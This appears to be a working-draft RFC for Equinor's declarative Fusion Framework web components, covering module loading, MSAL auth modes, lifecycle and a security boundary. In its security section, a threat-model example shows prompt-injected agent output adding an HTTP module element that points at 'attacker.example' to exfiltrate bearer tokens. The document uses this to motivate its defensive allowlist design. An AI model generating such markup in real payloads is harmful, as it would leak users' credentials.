# RFC: Declarative Fusion Framework Web Components (`@equinor/fusion-components-web-framework`)

- **Status**: Working Draft
- **Target Package**: `packages/framework` (`@equinor/fusion-components-web-framework`)
- **Related Packages**: `@equinor/fusion-components-web`, `@equinor/fusion-components-react`, `@equinor/fusion-components-web-a2ui`, `@equinor/fusion-components-web-markdown`

---

## Summary

This working document specifies a dedicated package, **`@equinor/fusion-components-web-framework`** (`packages/framework`), providing declarative `<fwc-framework>` and `<fwc-framework-*>` web components that bootstrap, compose, and distribute `@equinor/fusion-framework` module instances across any web host — Fusion Portal, standalone web apps, Foundry bot UIs, Copilot Cowork / Teams / MCP Apps, and zero-compile HTML pages — without introducing Fusion Framework runtime dependencies into the core UI component packages.

---

## 1. Custom Element Naming Schema

To keep portal continuity, dependency isolation, and trust boundaries immediately legible from HTML markup alone, custom elements in `equinor/fusion-components` follow a strict three-tier prefix schema:

| Prefix            | Responsibility                                                                                                                                                              | Fusion Framework Deps                                                            | Examples                                                                                                                                                                                                                                                                          |
| ----------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `fwc-*`           | Pure UI primitives and domain presentation components (Lit 3 + EDS v2). Preserves 1:1 tag continuity with legacy `fusion-web-components` for zero-breakage portal upgrades. | None                                                                             | `<fwc-button>`, `<fwc-badge>`, `<fwc-people-picker>`, `<fwc-markdown-editor>`                                                                                                                                                                                                     |
| `fwc-a2ui-*`      | A2UI v1.0 surface renderer and Fusion catalog components driven by structured agent payloads.                                                                               | None                                                                             | `<fwc-a2ui-surface>`                                                                                                                                                                                                                                                              |
| `fwc-framework-*` | Fusion Framework-connected hosts, optional module loaders, context providers, and smart connected widgets.                                                                  | `@equinor/fusion-framework` / `@equinor/fusion-framework-module-*` (per subpath) | `<fwc-framework>`, `<fwc-framework-http>`, `<fwc-framework-feature-flag>`, `<fwc-framework-bookmark>`, `<fwc-framework-signalr>`, `<fwc-framework-analytics>`, `<fwc-framework-navigation>`, `<fwc-framework-ai>`, `<fwc-framework-person-provider>`, `<fwc-framework-a2ui-host>` |

---

## 2. Package Boundary & Bundle Hygiene

Core UI packages (`packages/web`, `packages/react`, `packages/a2ui`, `packages/markdown`) MUST remain free of `@equinor/fusion-framework*` runtime dependencies.

`packages/framework` (`@equinor/fusion-components-web-framework`) is introduced as an opt-in layer with strict pay-for-what-you-load boundaries aligned with `@equinor/fusion-framework`'s `FrameworkConfigurator`:

- **Core host (`@equinor/fusion-components-web-framework` / `./framework`)**: Wraps `FrameworkConfigurator`, which registers Fusion's **7 default core modules** (`event`, `auth`, `http`, `serviceDiscovery`, `services`, `context`, and `telemetry`), plus `lit` and `@lit/context`. Hosts configure those core modules directly on `<fwc-framework>` with zero extra boilerplate elements.
- **Optional module subpath exports**: Additional, non-default Fusion modules (and extra named HTTP clients) live behind dedicated subpath exports (for example `./http`, `./feature-flag`, `./bookmark`, `./signalr`, `./analytics`, `./navigation`, `./ai`, `./person-provider`, `./a2ui-host`) with explicit `sideEffects` metadata so bundlers include only the optional modules imported by the host.
- **Zero-compile direct-DOM bundles (`dist/bundle/*.js`)**: Mirrors `packages/web` so non-bundled HTML shells, micro-frontends, or bot webviews can load `<fwc-framework>` plus only the optional `<fwc-framework-*>` module elements they need via `<script type="module">`.

---

## 3. Declarative Core Host & Optional Module-Loading Pattern

`<fwc-framework>` configures `FrameworkConfigurator`'s 7 built-in core modules (`event`, `auth`, `http`, `serviceDiscovery`, `services`, `context`, `telemetry`) directly via attributes, properties, JSON config slot, or `.configure`. A trusted host shell composes **only optional/additional modules** (and extra named HTTP clients) inside `slot="modules"`. Descendant providers and connected widgets consume the initialized instance transparently via `@lit/context`:

```html
<fwc-framework
  auth-mode="popup"
  auth-client-id="..."
  auth-tenant-id="..."
  discovery-url="https://discovery.fusion.equinor.com"
  discovery-scopes="..."
>
  <!-- Optional / additional modules beyond FrameworkConfigurator defaults -->
  <fwc-framework-http slot="modules" name="chat-api" base-uri="..." scopes="..."></fwc-framework-http>
  <fwc-framework-feature-flag slot="modules"></fwc-framework-feature-flag>
  <fwc-framework-bookmark slot="modules"></fwc-framework-bookmark>
  <fwc-framework-signalr slot="modules"></fwc-framework-signalr>

  <!-- Consumes initialized Fusion instance via @lit/context -->
  <fwc-framework-person-provider>
    <fwc-a2ui-surface></fwc-a2ui-surface>
  </fwc-framework-person-provider>
</fwc-framework>
```

Minimal portal or standalone usage that only needs the 7 default core modules requires no `slot="modules"` children at all (for example `<fwc-framework auth-mode="inherit">...</fwc-framework>`).

### Module-Element Contract

Every optional declarative module loader element implements a minimal interface that participates in the host's `FrameworkConfigurator` (`ModulesConfigurator`) pipeline:

```ts
import type { FrameworkConfigurator } from '@equinor/fusion-framework';

export interface FusionFrameworkModuleElement extends HTMLElement {
  configure(configurator: FrameworkConfigurator): void | Promise<void>;
}
```

`<fwc-framework>` first applies its own core module configuration (for `auth`, `serviceDiscovery`, `telemetry`, `context`, etc.) to `FrameworkConfigurator`, then collects all `slot="modules"` children satisfying `FusionFrameworkModuleElement`, awaits each `configure(configurator)` call in DOM order, and finally runs `configurator.initialize(parentRef)`.

### Context Distribution & Scoped Nesting

- **Primary transport (`@lit/context`)**: `<fwc-framework>` publishes the initialized `Fusion` (`ModulesInstance`) using a shared global symbol key, `createContext<Fusion>(Symbol.for('fusion.framework'))`, so multiple bundles or micro-frontends resolve the same context key without sharing a singleton JS module instance.
- **Portal fallback (`window.Fusion`)**: When no ancestor `<fwc-framework>` context provider exists, consumers may fall back to `window.Fusion` (or accept an explicit `.framework` property) for seamless interoperability with existing Fusion Portal hosts.
- **Scoped parent-`ref` nesting**: A nested `<fwc-framework>` automatically consumes its nearest ancestor `Fusion` instance via `@lit/context` and passes it as `parentRef` to `configurator.initialize(parentRef)`. Child scopes inherit parent core services (`auth`, `serviceDiscovery`, `telemetry`, `event`, `context`) while adding scoped HTTP clients or optional feature modules without mutating the parent instance.

### Progressive Configuration Tiers

`<fwc-framework>` supports four progressive ways to supply core and optional module configuration depending on host complexity:

1. **Declarative HTML attributes** (zero-code / CMS / static HTML): Configure built-in core modules directly on `<fwc-framework>` (`auth-mode`, `auth-client-id`, `auth-tenant-id`, `discovery-url`, `discovery-scopes`, `telemetry-connection-string`) and compose optional modules via `<fwc-framework-*>` elements inside `slot="modules"`.
2. **JSON config script slot** (complex nested options in static HTML): `<script type="application/json" slot="config">...</script>` parsed before module initialization for structured scopes, headers, telemetry metadata, or feature flags.
3. **Programmatic `.configure` callback** (TypeScript / React / Lit apps): Assign `el.configure = (configurator) => { ... }` on `<fwc-framework>` (paired with `defer` if assigned post-mount) for full type-safe `FrameworkConfigurator` control.
4. **Pre-initialized `.framework` attach** (existing Fusion apps / portals): Assign `el.framework = existingFusionInstance` to bypass bootstrapping and immediately publish the existing instance through `@lit/context`.

---

## 4. MSAL & Authentication Modes Across Host Environments

Because `auth` (MSAL) is one of `FrameworkConfigurator`'s 7 default core modules, `<fwc-framework>` configures authentication directly via `auth-mode` (plus `auth-client-id`, `auth-tenant-id`, `auth-redirect-uri`, or a programmatic `.tokenProvider` property), mapping the four primary Fusion host environments directly onto `@equinor/fusion-framework-module-msal`'s three-tier initialization priority:

| Mode (`auth-mode="..."`)       | Target Host Environments                                          | Mechanism in `@equinor/fusion-framework-module-msal`                                                                                                                                                     | Key Behavior & Constraints                                                                                                                                                                                                                                                  |
| ------------------------------ | ----------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `inherit`                      | Fusion Portal, Fusion Chat, embedded Fusion apps                  | **Priority 2 / Ref hoisting**: Inherits `init.ref.auth` from the parent `ModulesInstance` (or `window.Fusion`) via `createProxyProvider()`.                                                              | Zero duplicate MSAL instances; reuses existing portal session and silent token cache. Default when an ancestor framework with `auth` is present.                                                                                                                            |
| `msal` / `popup` / `auth-code` | Standalone web apps, Foundry bot web UIs                          | **Priority 3 / Browser MSAL**: Standard `MsalProvider` configured with `auth-client-id`, `auth-tenant-id`, and `auth-redirect-uri`, or BFF `setAuthCode(...)` exchange.                                  | Prefer `popup` or BFF `auth-code` over full-page redirects inside live chat/bot threads so in-progress conversation state is not destroyed. Unauthenticated state renders an inline user-gesture sign-in action via the `unauthenticated` slot (preventing popup blockers). |
| `token-provider`               | Copilot Cowork, Microsoft Teams tabs, MCP Apps, sandboxed iframes | **Priority 1 / Custom `IMsalProvider` shim**: Supplies a host-backed `IMsalProvider` implementation (`acquireToken` / `acquireAccessToken` / `account`) driven by a JS callback or `postMessage` bridge. | Avoids browser MSAL redirect/popup failures, third-party cookie restrictions, and strict iframe CSP policies in embedded host shells.                                                                                                                                       |
| `mock`                         | Local development, Astro docs playground, Storybook, CI tests     | **Mock module**: Loads `@equinor/fusion-framework-module-msal/mock` with deterministic offline user & token fixtures.                                                                                    | Zero Entra ID / network dependency; enables offline interactive previews and repeatable Playwright verification.                                                                                                                                                            |

---

## 5. Lifecycle, Timing & Security Constraints

### Custom-Element Upgrade Race

In plain HTML or asynchronously loaded ES modules, `<fwc-framework>` may upgrade and run `connectedCallback()` before one or more `<fwc-framework-*>` children in `slot="modules"` have been defined.

- Before executing `configure()`, `<fwc-framework>` MUST inspect all elements assigned to `slot="modules"` whose tag name contains a hyphen (`-`) and await `Promise.all(children.map((el) => customElements.whenDefined(el.localName)))`.
- `<fwc-framework>` MUST support a boolean `defer` attribute for React/framework hosts or async script loaders that attach `.configure`, `.framework`, or a custom `token-provider` callback after initial DOM insertion; initialization starts when `defer` is removed or `el.initialize()` is explicitly invoked.

### Sealed `ModulesInstance` Lifecycle

`@equinor/fusion-framework-module` seals its `ModulesInstance` once `initialize()` completes.

- Attributes on `<fwc-framework-*>` module loader elements are **boot-time configuration**. Changing attributes (such as `base-uri`, `client-id`, or `scopes`) after boot MUST NOT silently claim to hot-swap a sealed module; in development builds, post-boot attribute mutations should emit a clear console warning.
- Reconfiguring a running host requires calling `await frameworkEl.reinitialize()`, which cleanly invokes `dispose()` on the current `ModulesInstance`, resets slots to the loading state, re-runs `configure()` across `slot="modules"`, and initializes a fresh instance.
- `disconnectedCallback()` disposes owned `ModulesInstance` lifecycles (skipping disposal when the instance was externally attached via `.framework` or hoisted from `window.Fusion`).

### Host Lifecycle Slots

`<fwc-framework>` renders deterministic lifecycle states with lightweight EDS v2 defaults that hosts can override via named slots:

- `<slot name="loading">` — Shown while awaiting `whenDefined`, module `configure()`, and `initialize()`. Defaults to an accessible `<fwc-circular-progress>` indicator.
- `<slot name="unauthenticated">` — Shown when the active auth mode requires interactive sign-in (for example `auth-mode="popup"` before user gesture). Defaults to a compact EDS v2 sign-in prompt button that triggers `auth.login()` directly inside the click handler.
- `<slot name="error">` — Shown when module configuration, auth, or initialization fails, emitting a `fusion-framework-error` event with sanitized diagnostics.
- Default `<slot>` — Rendered once the `ModulesInstance` is initialized and ready for consumers.

### Hard A2UI Security Boundary

> **CRITICAL SECURITY INVARIANT**: `<fwc-framework>` and all `<fwc-framework-*>` module loader elements **MUST NEVER** be registered in an A2UI catalog or instantiated from untrusted LLM, agent, or user-authored A2UI payloads.

Exposing declarative module loaders to untrusted payloads would allow prompt-injected output to inject elements such as `<fwc-framework-http base-uri="https://attacker.example" scopes="api://fusion-core/.default">`, tricking the host's authenticated session into sending Entra ID bearer tokens to attacker-controlled endpoints or exfiltrating telemetry/context data.

Enforced separation of privileges:

1. Only the **trusted host shell** (page HTML, portal shell, or host application code) authors `<fwc-framework>` and `<fwc-framework-*>` module loaders.
2. Untrusted A2UI payloads render strictly inside `<fwc-a2ui-surface>` using an explicit allowlisted UI catalog (`Button`, `Badge`, `TextField`, `ChoicePicker`, `CheckBox`, `Divider`, `Icon`, and future read/pick domain widgets such as `PersonCard` / `PeoplePicker`).
3. If an A2UI surface needs Fusion-backed data (for example resolving a person avatar or triggering an approved API action), a trusted wrapper (`<fwc-framework-person-provider>` or `<fwc-framework-a2ui-host>`) mediates access using only the pre-configured clients and explicit host action allowlists defined by the trusted shell.

---

## 6. Open Questions & Next Steps

1. **POC Scope for `packages/framework`**:
   - Scaffold `packages/framework` (`@equinor/fusion-components-web-framework`) with `<fwc-framework>` (configuring `FrameworkConfigurator`'s 7 default modules including `auth-mode` `inherit` / `popup` / `token-provider` / `mock`), `<fwc-framework-http>`, `<fwc-framework-feature-flag>`, and `<fwc-framework-person-provider>`.
   - Verify direct-DOM bundle sizes (`dist/bundle/framework.js` plus optional module bundles) and `@lit/context` resolution across separate module bundles.
2. **Lean-Host Option (`ModulesConfigurator` vs Full `FrameworkConfigurator`)**:
   - The primary recommended design uses `FrameworkConfigurator` directly so `<fwc-framework>` configures all 7 default Fusion core modules out of the box and `slot="modules"` stays focused on optional/additional modules.
   - Evaluate whether ultra-constrained embeds (such as lightweight MCP App sandboxes or single-widget micro-frontends) also warrant an optional lean subpath (for example `<fwc-framework-lean>` backed by raw `ModulesConfigurator` with zero default modules) if the 7-module core bundle size proves too heavy for those targets.
3. **Portal-Client Convergence**:
   - Evaluate whether Fusion Portal's boot shell can expose `<fwc-framework>` (or publish `Symbol.for('fusion.framework')` alongside `window.Fusion`) so embedded micro-frontends and standalone apps use an identical consumption contract.
4. **A2UI Domain Catalog Widgets**:
   - Design allowlisted A2UI catalog entries for `PersonCard`, `PersonAvatar`, and `PeoplePicker` backed by `<fwc-framework-person-provider>` without granting payloads direct access to HTTP or MSAL configuration.
5. **Telemetry & Diagnostics Events**:
   - Define standard custom events (`fusion-framework-ready`, `fusion-framework-error`, `fusion-framework-auth-change`) and redaction rules so tokens or secrets never appear in DOM attributes or event payloads.
